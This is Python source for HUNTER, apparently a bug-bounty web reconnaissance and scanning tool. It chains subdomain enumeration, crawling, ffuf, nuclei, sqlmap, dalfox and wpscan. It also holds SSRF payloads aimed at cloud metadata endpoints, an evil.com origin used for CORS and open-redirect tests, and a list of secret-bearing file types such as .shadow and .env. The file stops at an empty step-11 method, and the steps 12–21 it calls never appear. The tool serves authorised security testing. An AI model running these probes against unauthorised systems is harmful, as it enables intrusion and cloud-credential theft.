"""
HUNTER — Web Application Bug Bounty Platform
Full local-first recon for web targets covering 22 ordered steps.
"""

import hashlib
import json
import os
import re
import tempfile
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from typing import Any
from urllib.parse import urljoin, urlparse

import requests

from core.logger import c, log, section
from core.utils import (
    _cmd_exists,
    _run,
    _run_json,
    _tmp_write,
    extract_domain,
    slugify,
)

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

INTERESTING_EXTENSIONS = (
    ".bak", ".sql", ".env", ".config", ".zip",
    ".tar.gz", ".log", ".yaml", ".yml", ".key",
    ".pem", ".passwd", ".shadow", ".htpasswd",
)

INTERESTING_PATHS = (
    "/admin", "/api", "/graphql", "/swagger", "/swagger-ui",
    "/swagger.json", "/openapi.json", "/.git", "/phpinfo.php",
    "/.env", "/backup", "/debug", "/console", "/actuator",
    "/api-docs", "/v1", "/v2", "/.htaccess", "/robots.txt",
    "/sitemap.xml", "/crossdomain.xml", "/clientaccesspolicy.xml",
    "/server-status", "/server-info", "/.DS_Store",
)

COMMON_SUBS = [
    "www", "mail", "remote", "blog", "webmail", "server", "ns1", "ns2",
    "smtp", "secure", "vpn", "m", "shop", "ftp", "admin", "api", "dev",
    "staging", "test", "portal", "intranet", "mx", "app", "dashboard",
    "auth", "login", "support", "help", "forum", "beta", "cdn", "img",
    "images", "static", "assets", "media", "upload", "uploads", "backup",
    "git", "svn", "jenkins", "jira", "confluence", "gitlab", "grafana",
    "kibana", "elasticsearch", "redis", "mysql", "postgres", "mongo",
]

FFUF_EXTENSIONS = ".php,.asp,.aspx,.jsp,.bak,.sql,.zip,.env,.config,.log,.txt,.xml,.json,.yaml"

REDIRECT_PARAMS = ["redirect", "url", "next", "return", "goto", "link", "dest", "destination", "continue", "redir", "returnUrl", "returnTo", "forward"]

NUCLEI_TEMPLATES = [
    "cves/",
    "exposed-panels/",
    "misconfigurations/",
    "default-logins/",
    "exposures/",
    "takeovers/",
    "vulnerabilities/",
]

REQUEST_TIMEOUT = 15


# ---------------------------------------------------------------------------
# Helper: safe HTTP GET
# ---------------------------------------------------------------------------

_AUTH_HEADERS: dict[str, str] = {}   # populated from opts["custom_headers"] in run_recon


def _http_get(url: str, headers: dict = None, timeout: int = REQUEST_TIMEOUT) -> requests.Response | None:
    try:
        merged = {**_AUTH_HEADERS, **(headers or {})}
        resp = requests.get(url, headers=merged, timeout=timeout,
                            allow_redirects=True, verify=False)
        return resp
    except Exception:
        return None


def _http_options(url: str, headers: dict = None, timeout: int = REQUEST_TIMEOUT) -> requests.Response | None:
    try:
        resp = requests.options(
            url,
            headers=headers or {},
            timeout=timeout,
            verify=False,
        )
        return resp
    except Exception:
        return None


# ---------------------------------------------------------------------------
# Platform
# ---------------------------------------------------------------------------

class WebPlatform:
    PLATFORM = "web"

    # ------------------------------------------------------------------ #
    #  run_recon                                                           #
    # ------------------------------------------------------------------ #

    def run_recon(self, target: str, opts: dict) -> dict:
        """Run all 22 recon steps and return a structured findings dict."""
        import urllib3
        urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

        section(f"WEB RECON — {target}")

        domain = extract_domain(target)
        slug   = slugify(domain)

        recon: dict[str, Any] = {
            "target":            target,
            "domain":            domain,
            "slug":              slug,
            "valid":             False,
            "subdomains":        [],
            "live_urls":         [],
            "historical_urls":   [],
            "interesting_params":[],
            "interesting_files": [],
            "interesting_paths": [],
            "crawled_endpoints": [],
            "forms":             [],
            "js_files":          [],
            "hidden_params":     {},
            "tech":              {},
            "waf":               {},
            "ffuf_findings":     [],
            "nuclei_findings":   [],
            "cors_issues":       [],
            "ssrf_candidates":   [],
            "open_redirects":    [],
            "sqli_findings":     [],
            "xss_findings":      [],
            "smuggling_hints":   [],
            "git_exposed":       [],
            "jwt_found":         [],
            "wordpress":         {},
            "screenshots":       [],
            "errors":            [],
            # Extended vuln coverage (steps 12-21)
            "takeover_candidates":  [],
            "host_header_issues":   [],
            "smuggling_findings":   [],
            "cache_poison_issues":  [],
            "oauth_jwt_issues":     [],
            "lfi_findings":         [],
            "xxe_findings":         [],
            "upload_findings":      [],
            "csrf_crlf_findings":   [],
            "race_info_findings":   [],
        }

        # Step 0 — target validation
        recon = self._step0_validate(target, domain, recon)
        if not recon["valid"]:
            log("Target validation failed — aborting recon", level="error")
            return recon

        # Step 1 — subdomain enumeration
        recon = self._step1_subdomains(domain, recon)

        # Step 2 — DNS + HTTP validation
        recon = self._step2_validate_live(domain, recon)

        # Step 3 — historical URL discovery
        recon = self._step3_historical(domain, recon)

        # Step 4 — web crawling
        recon = self._step4_crawl(recon)

        # Step 5 — parameter discovery
        recon = self._step5_params(recon)

        # Step 6 — tech fingerprint + WAF
        recon = self._step6_tech_waf(recon)

        # Step 7 — directory & file discovery
        recon = self._step7_ffuf(slug, recon)

        # Step 8 — nuclei scan
        recon = self._step8_nuclei(recon)

        # Step 9 — targeted vuln checks
        recon = self._step9_vulns(recon)

        # Step 10 — WordPress specific
        recon = self._step10_wordpress(recon)

        # Step 11 — screenshots
        recon = self._step11_screenshots(slug, recon)

        # Step 12 — subdomain takeover
        recon = self._step12_takeover(domain, recon)

        # Step 13 — host header injection
        recon = self._step13_host_header(recon)

        # Step 14 — HTTP request smuggling
        recon = self._step14_smuggling(recon)

        # Step 15 — cache poisoning
        recon = self._step15_cache_poison(recon)

        # Step 16 — OAuth / JWT attacks
        recon = self._step16_oauth_jwt(recon)

        # Step 17 — LFI / path traversal
        recon = self._step17_lfi(recon)

        # Step 18 — XXE injection
        recon = self._step18_xxe(recon)

        # Step 19 — file upload bypass
        recon = self._step19_upload(recon)

        # Step 20 — CSRF / CRLF / clickjacking
        recon = self._step20_csrf_crlf(recon)

        # Step 21 — race conditions + information disclosure
        recon = self._step21_race_info(recon)

        log("Recon complete.", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 0 — Target validation                                         #
    # ------------------------------------------------------------------ #

    def _step0_validate(self, target: str, domain: str, recon: dict) -> dict:
        section("[0/11] Target Validation")

        if not target.startswith("http"):
            target = f"https://{domain}"

        log(f"Probing {target}", level="info")

        # dnsx
        if _cmd_exists("dnsx"):
            out = _run(f"echo {domain} | dnsx -silent -resp -json", timeout=30)
            if out:
                recon["valid"] = True
                log(f"dnsx: domain resolves — {domain}", level="ok")
        else:
            log("dnsx not found — skipping DNS check", level="warn")

        # httpx
        if _cmd_exists("httpx"):
            out = _run_json(f"echo {target} | httpx -silent -json -status-code -title -tech-detect -content-length", timeout=30)
            if out:
                recon["valid"] = True
                log(f"httpx: target is live — {target}", level="ok")
        else:
            log("httpx not found — falling back to requests", level="warn")
            resp = _http_get(target)
            if resp and resp.status_code < 500:
                recon["valid"] = True
                log(f"requests: target responded {resp.status_code}", level="ok")

        return recon

    # ------------------------------------------------------------------ #
    #  Step 1 — Subdomain enumeration                                     #
    # ------------------------------------------------------------------ #

    def _step1_subdomains(self, domain: str, recon: dict) -> dict:
        section("[1/11] Subdomain Enumeration")

        subs: set[str] = set()

        def _subfinder():
            if not _cmd_exists("subfinder"):
                log("subfinder not found — skipping", level="warn")
                return
            log("Running subfinder …", level="info")
            raw = _run(f"subfinder -d {domain} -silent", timeout=180)
            for line in raw.splitlines():
                s = line.strip().lower()
                if s:
                    subs.add(s)
            log(f"subfinder: {len(subs)} subs so far", level="ok")

        def _amass():
            if not _cmd_exists("amass"):
                log("amass not found — skipping", level="warn")
                return
            log("Running amass …", level="info")
            before = len(subs)
            raw = _run(f"amass enum -passive -d {domain} -silent", timeout=300)
            for line in raw.splitlines():
                s = line.strip().lower()
                if s and domain in s:
                    subs.add(s)
            log(f"amass: +{len(subs) - before} new subs", level="ok")

        def _crtsh():
            log("Querying crt.sh …", level="info")
            url = f"https://crt.sh/?q=%.{domain}&output=json"
            try:
                resp = requests.get(url, timeout=30)
                if resp.status_code == 200:
                    entries = resp.json()
                    before = len(subs)
                    for entry in entries:
                        names = entry.get("name_value", "")
                        for name in names.splitlines():
                            name = name.strip().lstrip("*.").lower()
                            if name.endswith(domain):
                                subs.add(name)
                    log(f"crt.sh: +{len(subs) - before} new subs", level="ok")
            except Exception as e:
                log(f"crt.sh failed: {e}", level="warn")

        with ThreadPoolExecutor(max_workers=3) as pool:
            futs = [pool.submit(_subfinder), pool.submit(_amass), pool.submit(_crtsh)]
            for f in as_completed(futs):
                _ = f.result()  # surface any exception as warning

        if not subs:
            log("No tools yielded results — using common-subs fallback", level="warn")
            for prefix in COMMON_SUBS:
                subs.add(f"{prefix}.{domain}")

        # always include the base domain itself
        subs.add(domain)
        recon["subdomains"] = sorted(subs)
        log(f"Total unique subdomains: {len(recon['subdomains'])}", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 2 — DNS + HTTP validation                                     #
    # ------------------------------------------------------------------ #

    def _step2_validate_live(self, domain: str, recon: dict) -> dict:
        section("[2/11] DNS + HTTP Validation")

        subs = recon["subdomains"]
        if not subs:
            return recon

        sub_file = _tmp_write("", subs)
        live_urls: list[str] = []

        # dnsx to filter resolving hosts
        resolving: list[str] = []
        if _cmd_exists("dnsx"):
            log(f"dnsx resolving {len(subs)} subdomains …", level="info")
            raw = _run(f"dnsx -l {sub_file} -silent", timeout=180)
            resolving = [l.strip() for l in raw.splitlines() if l.strip()]
            log(f"dnsx: {len(resolving)} resolving hosts", level="ok")
        else:
            log("dnsx not found — using all subs for httpx", level="warn")
            resolving = subs

        # httpx to find live HTTP services
        if resolving:
            resolving_file = _tmp_write("", resolving)
            if _cmd_exists("httpx"):
                log(f"httpx probing {len(resolving)} hosts …", level="info")
                raw = _run_json(
                    f"httpx -l {resolving_file} -silent -json "
                    f"-status-code -title -tech-detect -content-length -follow-redirects",
                    timeout=300,
                )
                for obj in raw:
                    url = obj.get("url") or obj.get("input", "")
                    if url:
                        live_urls.append(url)
                log(f"httpx: {len(live_urls)} live URLs", level="ok")
            else:
                log("httpx not found — probing with requests", level="warn")
                def _probe(host):
                    for scheme in ("https", "http"):
                        url = f"{scheme}://{host}"
                        resp = _http_get(url, timeout=8)
                        if resp and resp.status_code < 500:
                            return url
                    return None

                with ThreadPoolExecutor(max_workers=20) as pool:
                    for result in pool.map(_probe, resolving):
                        if result:
                            live_urls.append(result)
                log(f"requests probe: {len(live_urls)} live URLs", level="ok")

        recon["live_urls"] = list(dict.fromkeys(live_urls))
        log(f"Live URLs confirmed: {len(recon['live_urls'])}", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 3 — Historical URL discovery                                  #
    # ------------------------------------------------------------------ #

    def _step3_historical(self, domain: str, recon: dict) -> dict:
        section("[3/11] Historical URL Discovery")

        all_urls: set[str] = set()

        # gau
        if _cmd_exists("gau"):
            log("Running gau …", level="info")
            raw = _run(f"gau {domain} --threads 5 --timeout 60", timeout=240)
            for line in raw.splitlines():
                u = line.strip()
                if u:
                    all_urls.add(u)
            log(f"gau: {len(all_urls)} URLs", level="ok")
        else:
            log("gau not found — skipping", level="warn")

        # waybackurls
        if _cmd_exists("waybackurls"):
            log("Running waybackurls …", level="info")
            before = len(all_urls)
            raw = _run(f"echo {domain} | waybackurls", timeout=180)
            for line in raw.splitlines():
                u = line.strip()
                if u:
                    all_urls.add(u)
            log(f"waybackurls: +{len(all_urls) - before} URLs", level="ok")
        else:
            log("waybackurls not found — skipping", level="warn")

        recon["historical_urls"] = sorted(all_urls)

        # Extract unique parameters
        params: set[str] = set()
        for url in all_urls:
            parsed = urlparse(url)
            if parsed.query:
                for kv in parsed.query.split("&"):
                    key = kv.split("=")[0].strip()
                    if key:
                        params.add(key)
        recon["interesting_params"] = sorted(params)
        log(f"Unique parameters found: {len(params)}", level="ok")

        # Find interesting file extensions
        interesting_files: list[str] = []
        for url in all_urls:
            for ext in INTERESTING_EXTENSIONS:
                if ext in url.lower():
                    interesting_files.append(url)
                    break
        recon["interesting_files"] = interesting_files
        log(f"Interesting file URLs: {len(interesting_files)}", level="ok")

        # Find interesting paths
        found_paths: list[str] = []
        for url in all_urls:
            parsed = urlparse(url)
            path = parsed.path.lower()
            for ipath in INTERESTING_PATHS:
                if path.startswith(ipath.lower()):
                    found_paths.append(url)
                    break
        recon["interesting_paths"] = list(dict.fromkeys(found_paths))
        log(f"Interesting path URLs: {len(recon['interesting_paths'])}", level="ok")

        return recon

    # ------------------------------------------------------------------ #
    #  Step 4 — Web crawling                                              #
    # ------------------------------------------------------------------ #

    def _step4_crawl(self, recon: dict) -> dict:
        section("[4/11] Web Crawling")

        live = recon["live_urls"]
        if not live:
            log("No live URLs to crawl", level="warn")
            return recon

        crawled_endpoints: list[str] = []
        forms: list[dict] = []
        js_files: list[str] = []

        if _cmd_exists("katana"):
            live_file = _tmp_write("", live)
            log(f"katana crawling {len(live)} targets …", level="info")
            raw = _run(
                f"katana -list {live_file} -silent -jc -kf all -depth 3 -max-response-size 5000000",
                timeout=300,
            )
            for line in raw.splitlines():
                ep = line.strip()
                if ep:
                    crawled_endpoints.append(ep)
                    if ep.lower().endswith(".js"):
                        js_files.append(ep)
            log(f"katana: {len(crawled_endpoints)} endpoints, {len(js_files)} JS files", level="ok")
        else:
            log("katana not found — crawling with requests", level="warn")
            from html.parser import HTMLParser

            class _LinkParser(HTMLParser):
                def __init__(self, base):
                    super().__init__()
                    self.base = base
                    self.links: list[str] = []
                    self.forms_data: list[dict] = []
                    self._form: dict | None = None

                def handle_starttag(self, tag, attrs):
                    attrs_d = dict(attrs)
                    if tag == "a" and attrs_d.get("href"):
                        href = attrs_d["href"]
                        if href.startswith("http"):
                            self.links.append(href)
                        elif href.startswith("/"):
                            self.links.append(urljoin(self.base, href))
                    elif tag == "script" and attrs_d.get("src", "").endswith(".js"):
                        self.links.append(urljoin(self.base, attrs_d["src"]))
                    elif tag == "form":
                        self._form = {"action": attrs_d.get("action", ""), "method": attrs_d.get("method", "get"), "inputs": []}
                    elif tag == "input" and self._form is not None:
                        self._form["inputs"].append(attrs_d.get("name", ""))

                def handle_endtag(self, tag):
                    if tag == "form" and self._form is not None:
                        self.forms_data.append(self._form)
                        self._form = None

            visited: set[str] = set()
            for base_url in live[:10]:
                resp = _http_get(base_url)
                if not resp:
                    continue
                parser = _LinkParser(base_url)
                try:
                    parser.feed(resp.text)
                except Exception:
                    pass
                for link in parser.links:
                    if link not in visited:
                        visited.add(link)
                        crawled_endpoints.append(link)
                        if link.endswith(".js"):
                            js_files.append(link)
                forms.extend(parser.forms_data)

        # Limit to 200 endpoints
        recon["crawled_endpoints"] = list(dict.fromkeys(crawled_endpoints))[:200]
        recon["js_files"]          = list(dict.fromkeys(js_files))
        recon["forms"]             = forms
        log(f"Crawl done: {len(recon['crawled_endpoints'])} endpoints, {len(recon['forms'])} forms", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 5 — Parameter discovery                                       #
    # ------------------------------------------------------------------ #

    def _step5_params(self, recon: dict) -> dict:
        section("[5/11] Parameter Discovery")

        if not _cmd_exists("arjun"):
            log("arjun not found — skipping hidden parameter discovery", level="warn")
            return recon

        # Choose interesting endpoints to probe: prefer those with API/query paths
        candidates = [
            u for u in recon["crawled_endpoints"] + recon["interesting_paths"]
            if any(p in u for p in ("/api", "/search", "/query", "/user", "/item", "/product"))
        ][:15]

        if not candidates:
            candidates = recon["live_urls"][:5]

        hidden_params: dict[str, list[str]] = {}
        for url in candidates:
            log(f"arjun: {url}", level="info")
            raw = _run(
                f'arjun -u "{url}" --stable -q --rate-limit 10 -oT -',
                timeout=120,
            )
            found: list[str] = []
            for line in raw.splitlines():
                line = line.strip()
                if line and not line.startswith("[") and not line.startswith("*"):
                    found.append(line)
            if found:
                hidden_params[url] = found
                log(f"arjun: {len(found)} hidden params @ {url}", level="ok")

        recon["hidden_params"] = hidden_params
        log(f"Parameter discovery done: {sum(len(v) for v in hidden_params.values())} params across {len(hidden_params)} endpoints", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 6 — Tech fingerprint + WAF                                    #
    # ------------------------------------------------------------------ #

    def _step6_tech_waf(self, recon: dict) -> dict:
        section("[6/11] Tech Fingerprint + WAF Detection")

        live = recon["live_urls"]
        if not live:
            log("No live URLs for fingerprinting", level="warn")
            return recon

        tech_results:  dict[str, Any] = {}
        waf_results:   dict[str, str] = {}

        def _whatweb(url: str):
            if not _cmd_exists("whatweb"):
                return
            raw = _run(f'whatweb --quiet --log-json - "{url}"', timeout=30)
            for line in raw.splitlines():
                try:
                    obj = json.loads(line)
                    plugins = obj.get("plugins", {})
                    tech_results[url] = list(plugins.keys())
                    return
                except Exception:
                    pass

        def _wafw00f(url: str):
            if not _cmd_exists("wafw00f"):
                return
            raw = _run(f'wafw00f -a "{url}" -o - 2>/dev/null', timeout=30)
            for line in raw.splitlines():
                line_l = line.strip().lower()
                if "is behind" in line_l or "detected" in line_l:
                    waf_results[url] = line.strip()
                    return

        targets_to_probe = live[:20]

        with ThreadPoolExecutor(max_workers=5) as pool:
            futs = []
            for url in targets_to_probe:
                futs.append(pool.submit(_whatweb, url))
                futs.append(pool.submit(_wafw00f, url))
            for f in as_completed(futs):
                try:
                    f.result()
                except Exception as e:
                    log(f"fingerprint error: {e}", level="warn")

        if not tech_results:
            log("whatweb not found — headers-based fingerprint", level="warn")
            for url in targets_to_probe[:5]:
                resp = _http_get(url)
                if resp:
                    server    = resp.headers.get("Server", "")
                    x_powered = resp.headers.get("X-Powered-By", "")
                    tech_results[url] = [t for t in [server, x_powered] if t]

        recon["tech"] = tech_results
        recon["waf"]  = waf_results

        # Detect WordPress
        is_wp = False
        for url, techs in tech_results.items():
            for t in techs:
                if "wordpress" in str(t).lower() or "wp" in str(t).lower():
                    is_wp = True
                    break
        if not is_wp:
            for url in targets_to_probe[:5]:
                resp = _http_get(url)
                if resp and ("wp-content" in resp.text or "wp-includes" in resp.text):
                    is_wp = True
                    break

        recon["wordpress"]["detected"] = is_wp
        log(f"WordPress detected: {is_wp}", level="info")
        log(f"Tech fingerprint: {len(tech_results)} URLs profiled, {len(waf_results)} WAFs detected", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 7 — Directory & file discovery                                #
    # ------------------------------------------------------------------ #

    def _step7_ffuf(self, slug: str, recon: dict) -> dict:
        section("[7/11] Directory & File Discovery")

        live = recon["live_urls"]
        if not live:
            log("No live URLs for ffuf", level="warn")
            return recon

        if not _cmd_exists("ffuf"):
            log("ffuf not found — skipping directory discovery", level="warn")
            return recon

        # Pick a wordlist — prefer SecLists, fall back to shorter built-in
        wordlist_candidates = [
            "/usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt",
            "/usr/share/seclists/Discovery/Web-Content/common.txt",
            "/usr/share/wordlists/dirb/common.txt",
            "/opt/SecLists/Discovery/Web-Content/raft-medium-directories.txt",
        ]
        wordlist = next((w for w in wordlist_candidates if os.path.exists(w)), None)
        if not wordlist:
            # Write a minimal built-in list
            built_in = [
                "admin", "api", "backup", "config", "console", "dashboard", "debug",
                "dev", "docs", "env", "files", "git", "graphql", "health", "hidden",
                "includes", "index", "info", "install", "js", "lib", "login", "logs",
                "old", "panel", "php", "private", "secret", "server-status", "setup",
                "sql", "staging", "static", "swagger", "test", "tmp", "upload", "users",
                "var", "wp-admin", "wp-login.php",
            ]
            fd, wordlist = tempfile.mkstemp(prefix="hunter_wl_", suffix=".txt")
            os.close(fd)
            with open(wordlist, "w") as fh:
                fh.write("\n".join(built_in))
            log(f"Using built-in wordlist ({len(built_in)} entries)", level="warn")
        else:
            log(f"Using wordlist: {wordlist}", level="info")

        findings: list[dict] = []

        for url in live[:10]:
            url_hash = hashlib.md5(url.encode()).hexdigest()[:8]
            out_file = os.path.join(tempfile.gettempdir(), f"hunter_ffuf_{slug}_{url_hash}.json")

            cmd = (
                f'ffuf -u "{url}/FUZZ" -w "{wordlist}" '
                f'-e {FFUF_EXTENSIONS} '
                f'-mc 200,204,301,302,307,401,403,405 '
                f'-t 40 -timeout 10 -o "{out_file}" -of json -s'
            )
            log(f"ffuf: {url}", level="info")
            _run(cmd, timeout=300)

            if os.path.exists(out_file):
                try:
                    with open(out_file, "r", errors="replace") as fh:
                        data = json.load(fh)
                    for result in data.get("results", []):
                        findings.append({
                            "url":    result.get("url"),
                            "status": result.get("status"),
                            "length": result.get("length"),
                            "words":  result.get("words"),
                        })
                except Exception as e:
                    log(f"ffuf output parse error: {e}", level="warn")
                finally:
                    try:
                        os.remove(out_file)
                    except Exception:
                        pass

        recon["ffuf_findings"] = findings
        log(f"ffuf: {len(findings)} paths discovered across all targets", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 8 — Nuclei                                                    #
    # ------------------------------------------------------------------ #

    def _step8_nuclei(self, recon: dict) -> dict:
        section("[8/11] Nuclei Vulnerability Scan")

        live = recon["live_urls"]
        if not live:
            log("No live URLs for nuclei", level="warn")
            return recon

        if not _cmd_exists("nuclei"):
            log("nuclei not found — skipping", level="warn")
            return recon

        live_file = _tmp_write("", live)
        templates = ",".join(NUCLEI_TEMPLATES)

        log(f"nuclei scanning {len(live)} targets …", level="info")
        raw = _run(
            f"nuclei -l {live_file} -t {templates} "
            f"-severity critical,high,medium "
            f"-silent -json -no-interactsh",
            timeout=600,
        )

        findings: list[dict] = []
        for line in raw.splitlines():
            try:
                obj = json.loads(line.strip())
                findings.append({
                    "template":    obj.get("template-id", ""),
                    "severity":    obj.get("info", {}).get("severity", ""),
                    "name":        obj.get("info", {}).get("name", ""),
                    "url":         obj.get("matched-at", ""),
                    "description": obj.get("info", {}).get("description", ""),
                })
            except Exception:
                continue

        recon["nuclei_findings"] = findings
        log(f"nuclei: {len(findings)} findings", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 9 — Targeted vulnerability checks                             #
    # ------------------------------------------------------------------ #

    def _step9_vulns(self, recon: dict) -> dict:
        section("[9/11] Targeted Vulnerability Checks")

        live = recon["live_urls"]
        if not live:
            log("No live URLs for vuln checks", level="warn")
            return recon

        with ThreadPoolExecutor(max_workers=6) as pool:
            futs = {
                pool.submit(self._check_cors,        recon): "cors",
                pool.submit(self._check_ssrf,        recon): "ssrf",
                pool.submit(self._check_open_redirect,recon): "open_redirect",
                pool.submit(self._check_sqli,        recon): "sqli",
                pool.submit(self._check_xss,         recon): "xss",
                pool.submit(self._check_misc,        recon): "misc",
            }
            for fut in as_completed(futs):
                key = futs[fut]
                try:
                    result = fut.result()
                    if isinstance(result, dict):
                        recon.update(result)
                except Exception as e:
                    log(f"Vuln check [{key}] error: {e}", level="warn")

        log("Targeted vuln checks complete", level="ok")
        return recon

    def _check_cors(self, recon: dict) -> dict:
        issues: list[dict] = []
        use_corsy = _cmd_exists("corsy")

        if use_corsy:
            live_file = _tmp_write("", recon["live_urls"])
            log("corsy CORS check …", level="info")
            raw = _run(f"corsy -i {live_file} -t 5 --headers 'User-Agent: Mozilla/5.0'", timeout=180)
            for line in raw.splitlines():
                if "vulnerable" in line.lower() or "cors" in line.lower():
                    issues.append({"type": "corsy", "detail": line.strip()})
        else:
            log("corsy not found — manual CORS check", level="warn")
            evil_origin = "https://evil.com"
            for url in recon["live_urls"][:15]:
                resp = _http_get(url, headers={"Origin": evil_origin})
                if resp:
                    acao = resp.headers.get("Access-Control-Allow-Origin", "")
                    acac = resp.headers.get("Access-Control-Allow-Credentials", "")
                    if acao in (evil_origin, "*") or (acao and "evil" in acao):
                        issues.append({
                            "url":            url,
                            "ACAO":           acao,
                            "ACAC":           acac,
                            "reflected_evil": evil_origin in acao,
                        })
                        log(f"CORS issue: {url} → ACAO={acao}", level="ok")

        return {"cors_issues": issues}

    def _check_ssrf(self, recon: dict) -> dict:
        candidates: list[dict] = []
        ssrf_payloads = [
            "http://169.254.169.254/latest/meta-data/",
            "http://metadata.google.internal/computeMetadata/v1/",
            "http://169.254.169.254/",
        ]

        api_endpoints = [
            u for u in recon["crawled_endpoints"] + recon["live_urls"]
            if "/api/" in u or "/fetch" in u or "/proxy" in u or "/redirect" in u
        ][:20]

        url_params = ["url", "uri", "path", "dest", "destination", "redirect", "remote", "resource", "src"]

        for base_url in api_endpoints:
            parsed = urlparse(base_url)
            if not parsed.query:
                continue
            for param_kv in parsed.query.split("&"):
                key = param_kv.split("=")[0].strip().lower()
                if key in url_params:
                    for payload in ssrf_payloads:
                        test_url = base_url.replace(f"{key}=", f"{key}={payload}")
                        resp = _http_get(test_url, timeout=10)
                        if resp and ("169.254" in resp.text or "metadata" in resp.text.lower() or "ami-id" in resp.text.lower()):
                            candidates.append({"url": test_url, "payload": payload, "status": resp.status_code})
                            log(f"SSRF candidate: {test_url}", level="ok")

        return {"ssrf_candidates": candidates}

    def _check_open_redirect(self, recon: dict) -> dict:
        redirects: list[dict] = []
        payload = "https://evil.com"

        all_urls = list(dict.fromkeys(
            recon["historical_urls"] + recon["crawled_endpoints"]
        ))

        for url in all_urls:
            parsed = urlparse(url)
            if not parsed.query:
                continue
            for param_kv in parsed.query.split("&"):
                key = param_kv.split("=")[0].strip().lower()
                if key in REDIRECT_PARAMS:
                    test_url = re.sub(
                        rf"(?i)({re.escape(key)}=)[^&]*",
                        rf"\g<1>{payload}",
                        url,
                    )
                    try:
                        resp = requests.get(test_url, allow_redirects=False, timeout=10, verify=False)
                        location = resp.headers.get("Location", "")
                        if "evil.com" in location:
                            redirects.append({"url": test_url, "param": key, "location": location})
                            log(f"Open redirect: {test_url}", level="ok")
                    except Exception:
                        pass

        return {"open_redirects": redirects}

    def _check_sqli(self, recon: dict) -> dict:
        if not _cmd_exists("sqlmap"):
            log("sqlmap not found — skipping SQLi check", level="warn")
            return {"sqli_findings": []}

        findings: list[str] = []
        main_target = recon["live_urls"][0] if recon["live_urls"] else recon["target"]

        log(f"sqlmap crawl-1 on {main_target} …", level="info")
        raw = _run(
            f'sqlmap -u "{main_target}" --crawl=1 --level=1 --risk=1 '
            f'--batch --smart --output-dir=/tmp/sqlmap_hunter --forms --random-agent '
            f'2>&1 | grep -i "injectable\\|parameter\\|found"',
            timeout=300,
        )
        for line in raw.splitlines():
            line = line.strip()
            if line:
                findings.append(line)
                log(f"sqlmap: {line}", level="ok")

        return {"sqli_findings": findings}

    def _check_xss(self, recon: dict) -> dict:
        if not _cmd_exists("dalfox"):
            log("dalfox not found — skipping XSS check", level="warn")
            return {"xss_findings": []}

        findings: list[dict] = []

        # URLs with parameters are the best XSS candidates
        candidates = [
            u for u in recon["historical_urls"] + recon["crawled_endpoints"]
            if "?" in u
        ][:30]

        if not candidates:
            return {"xss_findings": []}

        candidates_file = _tmp_write("", candidates)
        log(f"dalfox pipe on {len(candidates)} URLs …", level="info")

        raw = _run(
            f"cat {candidates_file} | dalfox pipe --skip-bav --no-spinner "
            f"--timeout 10 --worker 5 --output-format plain",
            timeout=300,
        )
        for line in raw.splitlines():
            line = line.strip()
            if line and ("[V]" in line or "[POC]" in line or "xss" in line.lower()):
                findings.append({"detail": line})
                log(f"XSS: {line}", level="ok")

        return {"xss_findings": findings}

    def _check_misc(self, recon: dict) -> dict:
        """HTTP smuggling indicators, .git exposure, JWT detection."""
        smuggling_hints: list[dict] = []
        git_exposed:     list[str]  = []
        jwt_found:       list[dict] = []

        for url in recon["live_urls"]:
            # .git exposure
            git_url = url.rstrip("/") + "/.git/HEAD"
            resp = _http_get(git_url, timeout=8)
            if resp and resp.status_code == 200 and "ref:" in resp.text:
                git_exposed.append(git_url)
                log(f".git exposed: {git_url}", level="ok")

            # HTTP request smuggling indicator
            resp2 = _http_get(url)
            if resp2:
                te  = resp2.headers.get("Transfer-Encoding", "")
                cl  = resp2.headers.get("Content-Length", "")
                if te and cl:
                    smuggling_hints.append({"url": url, "Transfer-Encoding": te, "Content-Length": cl})

                # JWT detection
                jwt_re = re.compile(r"eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+")
                for match in jwt_re.finditer(resp2.text):
                    token = match.group(0)
                    jwt_found.append({"url": url, "token_prefix": token[:40] + "..."})
                    log(f"JWT found in response: {url}", level="ok")
                    break  # one per URL is enough

        return {
            "smuggling_hints": smuggling_hints,
            "git_exposed":     git_exposed,
            "jwt_found":       jwt_found,
        }

    # ------------------------------------------------------------------ #
    #  Step 10 — WordPress specific                                       #
    # ------------------------------------------------------------------ #

    def _step10_wordpress(self, recon: dict) -> dict:
        section("[10/11] WordPress Specific Scan")

        if not recon["wordpress"].get("detected"):
            log("WordPress not detected — skipping wpscan", level="info")
            return recon

        if not _cmd_exists("wpscan"):
            log("wpscan not found — skipping", level="warn")
            return recon

        wp_target = recon["live_urls"][0] if recon["live_urls"] else recon["target"]
        log(f"wpscan on {wp_target} …", level="info")

        raw = _run(
            f'wpscan --url "{wp_target}" --enumerate u,p,t,vp,vt --no-banner '
            f'--format json 2>/dev/null',
            timeout=300,
        )

        wp_data: dict = {"raw_findings": []}
        try:
            obj = json.loads(raw)
            wp_data["users"]   = list(obj.get("users", {}).keys())
            wp_data["plugins"] = list(obj.get("plugins", {}).keys())
            wp_data["themes"]  = list(obj.get("main_theme", {}).keys())
            wp_data["vulns"]   = [
                {"name": k, "issues": list(v.get("vulnerabilities", {}).keys())}
                for k, v in obj.get("plugins", {}).items()
                if v.get("vulnerabilities")
            ]
        except Exception:
            # Parse plain text output for key findings
            for line in raw.splitlines():
                line = line.strip()
                if line and ("[+]" in line or "[!" in line or "[i]" in line):
                    wp_data["raw_findings"].append(line)

        recon["wordpress"].update(wp_data)
        log(f"wpscan done: {len(wp_data.get('users', []))} users, {len(wp_data.get('plugins', []))} plugins", level="ok")
        return recon

    # ------------------------------------------------------------------ #
    #  Step 11 — Screenshots                                              #
    # ------------------------------------------------------------------ #

    def _step11_screenshots(self, slug: str, recon: dict) -> dict:
